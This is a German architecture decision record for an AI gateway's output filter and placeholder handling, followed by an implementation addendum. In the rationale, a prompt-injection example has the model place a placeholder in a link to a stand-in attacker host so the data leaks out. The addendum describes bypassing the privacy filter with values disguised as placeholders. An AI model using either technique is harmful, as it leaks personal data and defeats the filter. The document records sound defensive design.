# ADR-017: Antwortfilter und Platzhalter ohne Re-Identifikation im MVP

Version 0.1 (Entwurf Feinkonzept) · 15.12.2026 · Team Gateway AI — Chefarchitekt · Bezug: Master-Spezifikation v0.2 §01 P07, §02 Request Lifecycle Schritt 7, §03 Transformation, Output und Fail closed, §06 Fehlervertrag, §07 User Journey 4, §10 T04/T13, §11 R2; Team-Charter §13 (Demo-Schnitt D1)

## Status

| Feld | Wert |
|---|---|
| Status | Angenommen (Team), vorbehaltlich Freigabe am Phasentor |
| Datum des Entscheids | 15.12.2026 (Team); Freigabe am Phasentor 1 offen |
| Ticket | PRIV-03 (Output-Filter); berührt PRIV-02, API-01, UI-01 |
| Ersetzt / ersetzt durch | – |
| Abhängige ADRs | ADR-016 (Sprachen), ADR-018 (Routing), ADR-019 (Beobachtbarkeit), ADR-020 (Testarchitektur) |

## Owner

| Feld | Wert |
|---|---|
| ADR-Owner | Chefarchitekt |
| Beteiligte Fachrollen | Privacy Engineer, Security Engineer, API-Designer, UX/Frontend-Architekt, QA/Test Engineer |
| Annahme durch | Chefarchitekt/PO am Phasentor; Restrisiko-Abwägung zu OP-17-01 durch Owner LeLu KLG |

## Kontext

Die Spezifikation verlangt einen Ergebnisfilter und schliesst die automatische Reidentifikation im MVP aus. Sie lässt offen, *wie* die Antwort geprüft wird. Für den Demo-Schnitt D1 (Charter §13: «Antwortprüfung. Keine Wiederherstellung der Originalwerte in der Antwort; die Oberfläche erklärt die Platzhalter») muss das jetzt feststehen.

| Stelle | Vorgabe |
|---|---|
| Master v0.2 §01 P07 | Ergebnisfilter, keine automatische Reidentifikation im MVP (Must) |
| Master v0.2 §02 Lifecycle 7 | vollständige Antwort lokal puffern, Schema und Output prüfen, keine rohen Providerfehler, keine Tools, kein Streaming |
| Master v0.2 §03 Transformation | Platzhalter pro Request, gleiche Entität gleicher Platzhalter, Kollisionen mit nutzereigenen Platzhaltern erkennen und neutralisieren, kein persistentes Mapping, keine Reidentifikation, REDACT durch `[REDACTED]` |
| Master v0.2 §03 Output | bekannte Platzhalter zulässig, neue sensible Daten blockieren oder redigieren, Toolcalls und ungültiges Schema blockieren, UI escaped Text |
| Master v0.2 §03 Fail closed | Outputfilterfehler: kein ungeprüfter Output; bereits genehmigter Versand ist nicht rückholbar, Antwort sperren und dokumentieren |
| Master v0.2 §07 User Journey 4 | Antwort als escapeter Text, kein HTML-Rendering, Platzhalter erklären, keine Wiederherstellung |
| Master v0.2 §10 T04, T13 | neue sensible Daten, Toolcall, ungültiges JSON → Block/Redaction; Injection im Output ohne Wirkung |
| Master v0.2 §11 R2 | reversible Pseudonymisierung erst nach MVP: separater verschlüsselter Vault, Actor-/Session-Bindung, eigene Bedrohungsanalyse und DSFA-Screening |

Offene Lücken, die dieser ADR schliesst: GAP-A12 und GAP-RA-20 (Block oder Redaktion), GAP-B21 (Output-Policy), GAP-RA-32 (abgeschnittene Antworten), GAP-SEC-18 und OP-CC-01 (Platzhalter im Verlauf). Betroffene Invarianten: INV-02, INV-10, INV-13, INV-14, INV-15, INV-18, INV-42 (`docs/security/sicherheitsinvarianten.md`).

**Entscheidungsfragen:** (1) Welche Aktion folgt aus einem neuen sensiblen Treffer in der Antwort? (2) Wie werden fremde, erfundene und veränderte Platzhalter behandelt? (3) Werden Platzhalter in der Antwort durch Originalwerte ersetzt?

ANNAHME A-17-1: Die Platzhalter-Grammatik ist die aus `docs/ux/designsystem/komponente-text-vergleich.md` 2.1: `\[(REDACTED|[A-Z][A-Z0-9]*(?:_[A-Z][A-Z0-9]*)*_[1-9][0-9]{0,3})\]`. Der API-Vertrag muss sie festschreiben.

## Entscheidungstreiber

1. Sicherheitsinvarianten: kein ungeprüfter Output, fail closed, kein Mapping über das Request-Ende hinaus, keine Rohwerte in Fehlern und Logs.
2. Spezifikationstreue zu P07, §03 Output und T04 ohne neue Lockerung.
3. Vorhersehbarkeit: dieselbe Antwort führt zur selben Aktion; Regeln sind als Fixtures prüfbar.
4. Nutzen der Antwort: legitime Antworten nicht unnötig verwerfen, weil der Anbieteraufruf bereits bezahlt ist.
5. Umsetzbarkeit bis zum Demo D1 ohne zusätzlichen Zustand oder Dienst.

## Optionen

### Option A: Antwortfilter mit Block

Die Antwort durchläuft dieselbe Erkennung wie die Eingabe. Jeder neue sensible Treffer, gleich welcher Klasse, sperrt die ganze Antwort (403 `POLICY_BLOCKED`, `stage: output`). Bekannte Platzhalter sind zulässig. Einfach und streng, aber jede Musteradresse oder jeder Beispielname in einer legitimen Antwort verwirft einen bezahlten Aufruf.

### Option B: Antwortfilter mit klassenabhängiger Aktion (Redaktion, Block nur für BLOCK-Klassen)

Die Antwort durchläuft dieselbe Erkennung und dieselbe Policy-Momentaufnahme wie die Eingabe. Die Aktion je Datenklasse wird aus der Eingabe-Policy übernommen; PSEUDONYMIZE wird am Ausgang zu REDACT, weil ohne Mapping kein sinnvoller neuer Platzhalter möglich ist. BLOCK-Klassen sperren die Antwort, alles andere wird redigiert. Entspricht GAP-A12 Option (a).

### Option C: Flüchtige Re-Identifikation nur im Request-Speicher

Wie B, zusätzlich ersetzt das Gateway nach der Prüfung die vergebenen Platzhalter durch die Originalwerte aus der Zuordnung im Arbeitsspeicher und verwirft die Zuordnung am Request-Ende. Kein persistentes Mapping, aber eine automatische Reidentifikation.

### Option D: Keine Antwortprüfung (nur Schemaprüfung)

Der Adapter prüft Form und Schema, der Inhalt geht ungeprüft an den Client. Geringste Latenz und keine Fehlblockaden.

### Option E: Nur markieren für PERSON und CONTACT

Wie B, aber neue Namen und Kontaktangaben werden nicht verändert, nur gezählt und in der Oberfläche markiert (GAP-B21 Option (a)).

## Trade-offs

| Kriterium | A Block | B klassenabhängig | C flüchtige Re-ID | D keine Prüfung | E nur markieren |
|---|---|---|---|---|---|
| Sicherheit und Invarianten | erfüllt | erfüllt | INV-42 verletzt («keine Reidentifikation») | INV-10 verletzt | Leak neuer Kontaktdaten möglich |
| Spezifikationstreue | erfüllt | erfüllt | widerspricht P07, §03, §07 UJ4, Charter §13 | widerspricht §03 Output, P07, T04 | widerspricht T04, §04 PII-Leak |
| Datenschutz | streng | streng, Rest im Text bleibt lesbar | Rohwerte in der Antwort, bei API-Integrationen in fremden Logs | keine Kontrolle | schwach bei API-Weitergabe an Dritte |
| Nutzen der Antwort | gering bei Musterdaten | hoch | höchster Komfort | hoch | hoch |
| Kosten (bezahlte, verworfene Aufrufe) | hoch | mittel (nur BLOCK-Klassen) | wie B | keine | gering |
| Aufwand und Komplexität | gering | gering | mittel; Mehrrunden-Chat braucht Zustand (= R2) | minimal | gering |
| Betrieb (SaaS und On-Prem) | Klassifikationslast doppelt | Klassifikationslast doppelt | doppelt, plus Zuordnung im Pfad | einfach | doppelt |
| Umkehrbarkeit | leicht | leicht | Rücknahme bricht Nutzererwartung | leicht | leicht |

**Warum C verworfen wird (und R2 ausserhalb bleibt):**

1. P07, §03 und §07 User Journey 4 schliessen die Reidentifikation im MVP aus; Charter §3.6 und §13 übernehmen das für Demo D1.
2. Prompt Injection kann das Modell veranlassen, Platzhalter an gewählte Stellen zu setzen, zum Beispiel in eine Adresse `https://angriff.example/?q=[EMAIL_1]`. Nach der Rückersetzung steht der Originalwert in einem Link; rendert eine API-Integration Links oder lädt sie vorab, ist das ein Exfiltrationskanal (vgl. RISK-SEC-14).
3. Das Modell kann Platzhalter falsch zuordnen. Die Rückersetzung macht daraus falsche Aussagen über reale Personen mit echtem Namen.
4. Die Rückersetzung erzeugt Rohwerte nach der Prüfung. Entweder bleiben sie ungeprüft (Konflikt mit INV-10) oder eine zweite Prüfung sperrt sie als «neue» Treffer.
5. Im Mehrrunden-Chat stehen Platzhalter früherer Antworten im Verlauf. Sie zurückzuübersetzen verlangt eine Zuordnung über Requests hinweg, also Zustand mit Actor-/Session-Bindung. Das ist R2 mit eigenem Vault, eigener Bedrohungsanalyse und DSFA-Screening (§11).

C bleibt als spätere Option unter R2 beschrieben; Vorbedingungen siehe OP-17-04.

## Entscheid

**Option B.** Sie erfüllt P07, §03 Output und T04 ohne Zustand und ohne neuen Dienst, verwirft bezahlte Antworten nur bei BLOCK-Klassen und bleibt vorhersehbar, weil sie dieselbe Policy-Version wie die Eingabe verwendet. A ist strenger ohne Sicherheitsgewinn gegenüber B (redigierte Werte erreichen den Client nicht). D und E unterschreiten die Spezifikation. C ist im MVP ausgeschlossen (siehe oben).

### Begriffe

| Begriff | Bedeutung |
|---|---|
| Platzhalter | Zeichenfolge, die der Grammatik aus A-17-1 entspricht |
| vergebene Platzhalter `V` | Platzhalter, die die Transformation in diesem Request erzeugt hat |
| eingehende Platzhalter `E` | Platzhalter, die bereits in irgendeinem texttragenden Feld der Anfrage stehen (Nutzertext oder Verlauf) |
| bekannte Platzhalter `K` | `V ∪ E ∪ {[REDACTED]}`; lebt nur im Request-Objekt, wird nie serialisiert |

### Regeln zu Platzhaltern in der Anfrage

1. **R-17-01** Platzhalter werden je Request und je Typ ab 1 in der Reihenfolge des ersten Vorkommens über alle Nachrichten vergeben; gleiche Entität (gleicher normalisierter Wert, gleicher Typ) erhält im Request denselben Platzhalter.
2. **R-17-02 Kollision.** Jede Zeichenfolge aus `E` wird erkannt, nicht als Treffer gezählt, nicht verändert und unverändert gesendet. Ihre Nummer ist reserviert: Die Transformation überspringt jede Nummer, deren Platzhalter in `E` vorkommt. Damit hat innerhalb eines Requests keine Platzhalter-Zeichenfolge zwei Bedeutungen. Das ist die Neutralisierung im Sinn von §03 (Auslegung, siehe W4).
3. **R-17-03** Mehrrunden-Chat (OP-CC-01, Option B): Ein Platzhalter aus einer früheren Antwort im Verlauf ist ein eingehender Platzhalter nach R-17-02. Dieselbe Person kann in der neuen Runde eine andere Nummer erhalten. Das Gateway behauptet keine Identität über Requests hinweg.
4. **R-17-04** `V` und die Zuordnung Platzhalter → Original existieren nur im Arbeitsspeicher des Requests und werden am Request-Ende verworfen. Keine Persistenz, keine Serialisierung, kein Export, keine Hashes (INV-13, INV-42).

### Regeln zur Antwortprüfung

5. **R-17-05 Reihenfolge.** Adapter puffert und prüft Schema (L10/L11) → Antwortprüfung auf dem vollständigen Text → Auditabschluss → Auslieferung. Nur ein vom Filter erzeugtes `ReleasableResponse` kann ausgeliefert werden (INV-CAN-11). Kein Byte vorher.
6. **R-17-06 Bekannte Platzhalter.** Jeder Platzhalter aus `K` ist zulässig und bleibt unverändert. Erkennungstreffer, die vollständig innerhalb eines bekannten Platzhalters liegen, werden verworfen.
7. **R-17-07 Erfundene Platzhalter.** Ein Platzhalter in der Antwort, der nicht in `K` liegt (Beispiel `[PERSON_7]`), wird durch `[UNBEKANNT]` ersetzt. Die Zeichenfolge entspricht nicht der Grammatik und wird in der Oberfläche nicht als Platzhalter dargestellt. Kein Block, weil kein Originalwert betroffen ist; gezählt als `placeholders_unknown`.
8. **R-17-08 Veränderte Platzhalter.** Abwandlungen, die der Grammatik nicht entsprechen (`[Person_1]`, `PERSON_1`, `[PERSON 1]`, übersetzte Typnamen), gelten als gewöhnlicher Text und durchlaufen die normale Erkennung. Sie werden weder kanonisiert noch als Platzhalter dargestellt. Eine Kanonisierung ist ein späterer Ausbau (OP-17-03).
9. **R-17-09 Neue sensible Treffer.** Für jeden anderen Treffer gilt die Aktion seiner Datenklasse aus derselben Policy-Version wie bei der Eingabe, mit PSEUDONYMIZE → REDACT. Standardwerte §03:

   | Klasse | Eingabe | Antwort | Ergebnis |
   |---|---|---|---|
   | SECRET, HIGH_RISK, CH_ID, CONFIDENTIAL | BLOCK | BLOCK | ganze Antwort gesperrt |
   | FINANCIAL | REDACT | REDACT | Treffer → `[REDACTED]` |
   | CONTACT, PERSON | PSEUDONYMIZE | REDACT | Treffer → `[REDACTED]`, kein neuer Platzhalter |
   | Klasse mit ALLOW in der Policy | ALLOW | ALLOW | unverändert |

   Bei mehreren Treffern gilt die stärkste Aktion (BLOCK > REDACT > ALLOW). Ein Treffer, der einen bekannten Platzhalter teilweise überdeckt und darüber hinausreicht, ist ein neuer Treffer; die Aktion gilt für den ganzen Span.
10. **R-17-10 UNKNOWN am Ausgang.** Die Klasse UNKNOWN wird auf die Antwort nicht als Trefferklasse angewendet; eine Antwort ohne Treffer wird freigegeben. Unvollständige oder unsichere Klassifizierung sperrt nach R-17-13 (ANNAHME A-17-2, Auslegung von §03).
11. **R-17-11 Abgeschnittene Antwort** (`finish_reason: length`). Die Heuristik für ähnlich aussehende, ungültige Kennzeichen (§03 Detektion) gilt auch am Textende. Zusätzlich wird das letzte nicht durch Leerraum abgeschlossene Wortstück entfernt. `finish_reason` bleibt `length` (ANNAHME A-17-3, im Spike mit Fixtures zu belegen). War dieses Wortstück der ganze Text, bleibt nichts übrig. Allgemein gilt: Ist der Text nach der Antwortprüfung leer oder besteht er nur aus Leerraum, wird er nicht ausgeliefert, auch bei `finish_reason: stop`. Die Anfrage endet mit 502 `PROVIDER_ERROR` und `provider_dispatched: true`, wie bei leerem Inhalt nach R-17-12. Ein Anbieterfehler ist das nicht, denn die Antwort des Anbieters war gültig: Das Gateway protokolliert den Fall als `output_empty_after_check` und nicht als `provider_failed`, der Auditabschluss (`failed`) enthält den Entscheid der Antwortprüfung. Ohne diese Regel erhielte der Client `content: ""`, und das erneute Senden des Verlaufs scheiterte mit 400, weil `content` mindestens ein Zeichen verlangt.
12. **R-17-12 Toolcall, ungültiges Schema, nicht unterstützter Typ.** Werkzeugaufruf, mehrere Antwortvarianten, Nicht-Text-Teile, unbekannter `finish_reason`, ungültige Kodierung oder leerer Inhalt (ANNAHME A-17-4) erzeugen keinen prüfbaren Text: 502 `PROVIDER_ERROR`, Antwort verworfen (Adapter-Regel P-12, F20).
13. **R-17-13 Filterfehler (fail closed).** Kein Fehler führt zur Auslieferung.

   | Fall | HTTP / Code (Master §06) | `details.reason` | `provider_dispatched` |
   |---|---|---|---|
   | Detektor nicht erreichbar, Timeout, OOM, Warteschlange voll, L11-Frist überschritten | 503 `PRIVACY_UNAVAILABLE` | – | true |
   | Klassifikator-Resultat ungültig, widersprüchlich, abgeschnitten; Antwort zu lang; Sprache nicht unterstützt | 403 `POLICY_BLOCKED`, `stage: output` | `NOT_ANALYZABLE` | true |
   | unerwartete Ausnahme im Filter | 503 `PRIVACY_UNAVAILABLE` | – | true |
   | R-17-09 ergibt BLOCK | 403 `POLICY_BLOCKED`, `stage: output` | `POLICY_RULE` | true |

   Alle Fälle: `X-Should-Retry: false`, keine automatische Wiederholung durch das Gateway, kein Wechsel von Anbieter oder Modell (Fehlerkatalog R2, R4). `details`, `stage`, `reason` und `X-Should-Retry` sind Vorschläge des API-Entwurfs (API-ABW-02, -09); ohne deren Freigabe bleiben nur Code und Status.
14. **R-17-14 Fehlertext.** Statischer Katalogtext ohne Teile der Antwort, ohne Treffertext und ohne Platzhalter. Für die Sperre der Antwort gilt ÄV-FK-02: «Die Antwort wurde gemäss Organisationsrichtlinie gesperrt. Die Anfrage wurde an den KI-Anbieter übermittelt, die Antwort wird nicht ausgeliefert. Formulieren Sie die Anfrage anders.»
15. **R-17-15 Entscheid-Header.** `X-Privacy-Decision` trägt die stärkste Aktion über Eingabe und Antwort (`api-vertrag.md` 6.1). R-17-07 und R-17-11 ändern den Entscheid nicht.
16. **R-17-16 Prompt-Injection-Signale** in der Antwort sind ergänzende Heuristik und keine Sicherheitsgrenze (§03 Output). Die Antwort hat keinen Einfluss auf Policy, Route oder Berechtigungen (INV-25).

### Darstellung in der Oberfläche

1. Antworten erscheinen als escapeter Text (Textknoten, `white-space: pre-wrap`), ohne HTML, ohne Markdown, ohne automatische Verlinkung (INV-18, ADR-UX-01 in `ux-konzept.md` 7.1).
2. Platzhalter nach Grammatik werden hervorgehoben; ihr zugänglicher Name enthält nur Typ und Nummer. `[UNBEKANNT]` ist gewöhnlicher Text.
3. Der Hinweistext `chat.placeholders` erklärt die Platzhalter; keine Rückersetzung im Browser (`ux-konzept.md` 15, Punkt 4, Option c bleibt ausgeschlossen).
4. Eine Sperre nach Versand zeigt die Fehlerkarte mit dem Text aus R-17-14, ohne Teile der Antwort.

```mermaid
flowchart LR
  P["Antwort gepuffert"] --> S{"Schema gültig, nur Text?"}
  S -- nein --> E502["502 PROVIDER_ERROR"]
  S -- ja --> D{"Erkennung vollständig?"}
  D -- "technischer Fehler" --> E503["503 PRIVACY_UNAVAILABLE"]
  D -- "nicht analysierbar" --> E403N["403 POLICY_BLOCKED, NOT_ANALYZABLE"]
  D -- ja --> PH["Platzhalter: K behalten, übrige → [UNBEKANNT]"]
  PH --> H{"Stärkste Aktion neuer Treffer"}
  H -- BLOCK --> E403R["403 POLICY_BLOCKED, POLICY_RULE"]
  H -- "REDACT / ALLOW" --> T{"Sichtbarer Text übrig? (R-17-11)"}
  T -- "nein: leer oder nur Leerraum" --> E502L["502 PROVIDER_ERROR, Log output_empty_after_check"]
  T -- ja --> A["Auditabschluss, dann 200"]
```

## Validierung

| Nachweis | Abnahmekriterium | Zuständig (Rolle) | Ticket | Ergebnis |
|---|---|---|---|---|
| Machbarkeit R-17-02 und R-17-07 (Wegwerfskript, nur Standardbibliothek, nicht im Repo) | Verlauf aus `CC-REQ-04`: `E = {[PERSON_1]}`, vergeben `[PERSON_2]`, `[EMAIL_1]`, `[PERSON_3]`; `[PERSON_7]` → `[UNBEKANNT]`; `[Person_1]` und `[REDACTED]` unverändert | Chefarchitekt | PRIV-03 | erfüllt am 15.12.2026 (siehe unten) |
| T04 mit Fake-Provider | neue AHV-Nummer → 403; neue IBAN, E-Mail, Name → `[REDACTED]`; Toolcall, ungültiges JSON, zwei Varianten → 502; Kanarienwert in keiner Antwort, keinem Fehler, keinem Log | QA/Test Engineer | PRIV-03, QA-01 | offen |
| T13 | Antwort mit HTML, Skript, Markdown-Bild, Link-Referenz für `[PERSON_1]`, Injection-Text: als Text dargestellt, kein Request, keine Policy-Änderung (T-UX-07) | UX/Frontend-Architekt | UI-01 | offen |
| Fail closed (CL-13, T16 Ausgang) | jede Ausnahme und jeder Detektorausfall in L11 → keine Auslieferung, Code nach R-17-13 | Security Engineer | PRIV-03 | offen |
| Negativfälle «legitimer Inhalt bleibt» | Antwort nur mit bekannten Platzhaltern und ohne Treffer bleibt unverändert, Entscheid `allow` | QA/Test Engineer | PRIV-03 | offen |
| Abgeschnittene Antwort (R-17-11) | halbe IBAN und halbe E-Mail am Ende erscheinen nicht im Antworttext | Privacy Engineer | PRIV-03 | offen |

Ausgeführt am 15.12.2026 (Python 3, nur Standardbibliothek, Skript im privaten Arbeitsbereich):

```text
$ python3 -I check.py
inbound: ['[PERSON_1]']
issued: ['[EMAIL_1]', '[PERSON_2]', '[PERSON_3]']
('Guten Tag [PERSON_2]\n[PERSON_3] führt das Gespräch. Kopie an [EMAIL_1], [UNBEKANNT], [Person_1], [REDACTED].', 1)
```

**Neubeurteilung**, wenn eine Messung zeigt, dass R-17-09 mehr als einen vom Team festzulegenden Anteil legitimer Antworten sperrt, oder wenn der Auftraggeber R2 freigibt.

### Nachtrag 16.12.2026: Umsetzung in D1

Validierungsergebnis nach Regel 4 des [ADR-Index](README.md); der Entscheidtext oben bleibt unverändert. Grundlage: Code und Tests auf `main` vom 16.12.2026 (Merge-Commit `16e567e`); PR #16 (D1-05) mit dem Review-Befund der Stufe «blocker» (Umgehung des Filters durch gefälschte eingehende Platzhalter), behoben in Commit `57767e5`; PR #18 (D1-03) mit demselben Befund im Regel-Scanner (F1, Stufe «major»).

**Umgesetzte Regel.** Als Platzhalter in `E` und `K` zählen in D1 nur `[REDACTED]` und `[TYP_N]` mit einem Typnamen aus `PLACEHOLDER_LABEL` (`SECRET`, `HIGH_RISK`, `AHV`, `IBAN`, `CARD`, `EMAIL`, `PHONE`, `ADDRESS`, `IP`, `PERSON`, `CONFIDENTIAL`) und N von 1 bis 9999. `PLACEHOLDER_LABEL` enthält die Typnamen des Transformers; `SECRET`, `HIGH_RISK` und `AHV` vergibt er nie, weil das Plattform-Minimum die Klassen SECRET, HIGH_RISK und CH_ID immer sperrt (`PLATFORM_MINIMUM` in [`defaults.py`](../../packages/privacy/src/gw_privacy/policy/defaults.py)). Jede andere Zeichenfolge der Grammatik aus A-17-1, etwa `[ANHANG_2]` oder `[<IBAN>_1]`, ist gewöhnlicher Text. Ein Typname ausserhalb von `PLACEHOLDER_LABEL` heisst im Folgenden fremder Typname.

| Regel | Wortlaut | D1 |
|---|---|---|
| Begriff `E` | jede Zeichenfolge der Grammatik A-17-1 in einem texttragenden Feld der Anfrage | nur `[REDACTED]` und Zeichenfolgen mit einem Typnamen aus `PLACEHOLDER_LABEL` |
| R-17-02 | jede Zeichenfolge aus `E` ist kein Treffer, wird unverändert gesendet und reserviert ihre Nummer | gilt so nur für Platzhalter mit Typnamen aus `PLACEHOLDER_LABEL`; Zeichenfolgen mit fremdem Typnamen werden samt Inhalt wie gewöhnlicher Text geprüft und reservieren keine Nummer |
| R-17-06 | jeder Platzhalter aus `K = V ∪ E ∪ {[REDACTED]}` ist in der Antwort zulässig und bleibt unverändert, Treffer darin werden verworfen | `K` enthält nur `[REDACTED]` und Platzhalter mit Typnamen aus `PLACEHOLDER_LABEL`, auch wenn ein Aufrufer mehr übergibt |
| R-17-07 | Platzhalter ausserhalb von `K` → `[UNBEKANNT]` | unverändert; betrifft damit auch Zeichenfolgen mit fremdem Typnamen, die schon in der Anfrage standen |
| Egress-Recheck: D1-05 Abnahme 3 in [`release-d1-demo.md`](../backlog/release-d1-demo.md); INV-06 | ADR-017 enthält dazu keine Regel. D1-05: «jeder Treffer ausser vergebenen und eingehenden Platzhaltern → BLOCK», mit `V` und `E` aus ADR-017 | ausgenommen sind nur Treffer innerhalb von Platzhaltern aus `K` nach der engeren Regel |

| Stelle | Code | Tests |
|---|---|---|
| Platzhalter mit Typnamen aus `PLACEHOLDER_LABEL`, `K` | [`_findings.py`](../../packages/privacy/src/gw_privacy/_findings.py): `ISSUABLE_PLACEHOLDER`, `known_tokens`, `PlaceholderSpans`, `neutral_view` | [`test_findings.py`](../../packages/privacy/tests/pipeline_facade/test_findings.py): `test_issuable_placeholders`, `test_forged_tokens_are_never_spans`, `test_neutral_view_keeps_only_issuable_brackets` |
| Anfrage (R-17-02) | [`transform/__init__.py`](../../packages/privacy/src/gw_privacy/transform/__init__.py): `find_incoming_placeholders`; [`pipeline.py`](../../packages/privacy/src/gw_privacy/pipeline.py): `_analyse` | [`test_transform.py`](../../packages/privacy/tests/pipeline_facade/test_transform.py): `test_find_incoming_placeholders_keeps_only_issuable_labels`, `test_forged_tokens_reserve_no_number`; [`test_inspect.py`](../../packages/privacy/tests/pipeline_facade/test_inspect.py): `test_forged_placeholder_does_not_hide_a_value`, `test_forged_placeholder_with_custom_term_blocks`, `test_unknown_label_is_ordinary_text` |
| Regel-Scanner (D1-03) | [`rules/__init__.py`](../../packages/privacy/src/gw_privacy/rules/__init__.py): `_placeholder_spans` | [`test_scan_contract.py`](../../packages/privacy/tests/rules_scanner/test_scan_contract.py): `test_bracket_token_with_an_unissued_label_is_scanned` |
| Egress-Recheck | [`egress/__init__.py`](../../packages/privacy/src/gw_privacy/egress/__init__.py): `recheck_egress` | [`test_egress.py`](../../packages/privacy/tests/pipeline_facade/test_egress.py): `test_forged_token_never_counts_as_known` |
| Antwort (R-17-06, R-17-07) | [`output/__init__.py`](../../packages/privacy/src/gw_privacy/output/__init__.py): `_check`, `_replace_invented_placeholders` | [`test_output.py`](../../packages/privacy/tests/pipeline_facade/test_output.py): `test_forged_token_in_answer_becomes_unknown` |
| Gesamtablauf, auch mit echtem Scanner und mit 64 KiB Eingabe | – | [`test_integration.py`](../../packages/privacy/tests/pipeline_facade/test_integration.py): `test_forged_placeholder_hides_nothing`; [`test_adversarial_input.py`](../../packages/privacy/tests/pipeline_facade/test_adversarial_input.py): `test_adversarial_results_stay_correct` |

**Warum enger.** Die Grammatik erlaubt Grossbuchstaben und Ziffern im Typnamen. Damit passt ein Wert in die Form `[<Wert>_1]`: eine IBAN ohne Leerzeichen, eine AHV-Nummer ohne Punkte direkt hinter Buchstaben, ein Zugangsschlüssel aus Grossbuchstaben und Ziffern oder ein Mandantenbegriff wie in `[PROJEKT_FALKE_2]`. Nach R-17-02 wäre ein solcher Wert kein Treffer und ginge unverändert an den Anbieter; der Egress-Recheck nach D1-05 Abnahme 3 hielte ihn für einen eingehenden Platzhalter, und nach R-17-06 bliebe er auch in der Antwort unverändert. Die erste Fassung von D1-05 setzte den Wortlaut so um; das Review fand die Umgehung. Die engere Regel schliesst sie, ohne das Ziel von R-17-02 aufzugeben: Kollisionen sind nur mit Typnamen aus `PLACEHOLDER_LABEL` möglich, und deren Nummern bleiben reserviert.

**Folgen für Nutzer** (Standardwerte aus R-17-09):

| Zeichenfolge in der Anfrage | D1 | nach Wortlaut |
|---|---|---|
| `[PERSON_1]` | unverändert gesendet, Nummer reserviert, in der Antwort zulässig | gleich |
| `[ANHANG_2]` ohne Treffer | unverändert gesendet; wiederholt das Modell sie, steht in der Antwort `[UNBEKANNT]` | unverändert gesendet und in der Antwort erhalten |
| `[<IBAN>_1]` | IBAN geschwärzt, gesendet wird `[[REDACTED]_1]` | IBAN unverändert an den Anbieter |
| `[AHV<Nummer>_1]`, `[<Zugangsschlüssel>_1]`, `[PROJEKT_FALKE_2]` mit Mandantenbegriff «Falke» | Anfrage gesperrt, 403 `POLICY_BLOCKED`, kein Anbieteraufruf | Wert unverändert an den Anbieter |

Die Ersetzung durch `[UNBEKANNT]` ändert den Entscheid nicht (R-17-15). Wer in Vorlagen eigene nummerierte Platzhalter wie `[KUNDE_1]` verwendet, erhält sie in der Antwort nicht zurück (N-2). Ohne Nummer (`[KUNDE]`) passt die Zeichenfolge nicht auf die Grammatik und bleibt in Anfrage und Antwort gewöhnlicher Text. Die Web-Vorschau hebt `[PERSON_1]` und `[ANHANG_2]` als Platzhalter hervor und zählt beide unter «Ersetzt durch einen nummerierten Platzhalter» (`legendReplaced` in [`de.ts`](../../apps/web/src/texts/de.ts)), weil das Muster in [`PlaceholderText.tsx`](../../apps/web/src/pages/playground/PlaceholderText.tsx) jeden Typnamen aus Grossbuchstaben und Unterstrichen zulässt. Für `[PERSON_1]` ist das die bekannte Grenze aus W4 und OP-17-02. Für `[ANHANG_2]` kommt mit der engeren Regel ein neuer Widerspruch hinzu: Die Vorschau meldet «Ersetzt», das Gateway ersetzt nichts, und die Antwort zeigt `[UNBEKANNT]` (N-3).

**Einordnung.** Die engere Regel weicht nicht von der Master-Spezifikation ab: §03 verlangt, Kollisionen mit nutzereigenen Platzhaltern zu erkennen und zu neutralisieren, und lässt bekannte Platzhalter in der Antwort zu (Tabelle im Abschnitt «Kontext»). Beides erfüllt D1. Enger sind nur die Begriffe `E` und `K` und damit R-17-02 und R-17-06; die Grammatik aus A-17-1 bleibt unverändert und gilt weiter für R-17-07. Die Lücke des Wortlauts bestünde in jedem Release. Die engere Regel ist deshalb nicht als Abweichung nur für D1 gedacht und steht nicht in der Tabelle AB von [ADR-023](ADR-023-abweichungen-demo-d1.md); deren Abweichungen gelten nur für D1 und werden später abgelöst.

**Weiteres Vorgehen.** Bis zum Entscheid N-1 hält nur dieser Nachtrag die Abweichung vom Wortlaut fest.

1. PRIV-02 (Platzhaltervergabe) und PRIV-03 (Antwortprüfung) übernehmen die engere Regel mit den Tests oben.
2. API-01 schreibt im API-Vertrag die Grammatik aus A-17-1 und die Liste der Typnamen aus `PLACEHOLDER_LABEL` fest. Ohne die Liste fehlt UI-01 die Grundlage für N-3.
3. Threat Model (ARCH-01, R0; [Release-Plan](../backlog/release-plan.md) 5.2: «Threat Model und Datenflüsse aktualisiert auf den Stand nach D1»): RISK-SEC-19 in [`threat-model.md`](../security/threat-model.md) bewertet Platzhalter-Kollision und -Fälschung mit dem Restrisiko «kein Vertraulichkeitsverlust» und lässt nur im Request vergebene Platzhalter als bekannt gelten. Der Vektor «Wert in Platzhalterform» fehlt dort; nach dem Wortlaut von ADR-017 ginge der Wert unverändert an den Anbieter. RISK-SEC-19 wird um diesen Vektor ergänzt, mit den Tests aus der Tabelle oben als Nachweis; als bekannt gilt dort dann `K` nach der engeren Regel.
4. Die Anpassung von INV-42 in [`sicherheitsinvarianten.md`](../security/sicherheitsinvarianten.md) nach W4 (Backlog-Zeile «SEC (Dokument)» unten) verwendet die engere Definition von `E`.

**Offene Entscheide.** Die Nummern N-1 bis N-4 gelten nur für diesen Nachtrag; die Tabelle «Offene Punkte und Entscheidungen für den Auftraggeber» unten bleibt unverändert.

| Nr. | Entscheid | Optionen | Empfehlung | Entscheid durch |
|---|---|---|---|---|
| N-1 | Verbindliche Fassung der engeren Regel | (a) Folge-ADR ersetzt ADR-017 vollständig, Status hier «Ersetzt durch ADR-0NN»; (b) Folge-ADR entscheidet nur die Begriffe `E` und `K` und damit R-17-02 und R-17-06, ADR-017 behält seinen Status, die Zeile «Ersetzt / ersetzt durch» erhält «Begriffe E und K (R-17-02, R-17-06): ADR-0NN»; (c) kein Folge-ADR, R1 setzt den Wortlaut um | (b) als Folge-ADR in R0 unter ARCH-01: Die übrigen Regeln gelten weiter, eine vollständige Kopie ergäbe zwei Dokumente mit denselben Regeln. Die Statustabelle des ADR-Index kennt nur die vollständige Ablösung; der Teilstatus braucht dort einen Eintrag (Vorbilder: Teilstatus in [ADR-007](ADR-007-schluesselmanagement.md), Ablösung durch mehrere ADRs in ADR-023). (c) öffnet die Lücke wieder. ADR-017 am Phasentor erst zusammen mit dem Folge-ADR freigeben oder mit ausdrücklichem Vorbehalt zu R-17-02 und R-17-06; eine Freigabe des Wortlauts allein gäbe die Umgehung frei. | Chefarchitekt/PO am Phasentor (wie «Annahme durch» oben); Eintrag im ADR-Index: Integrator |
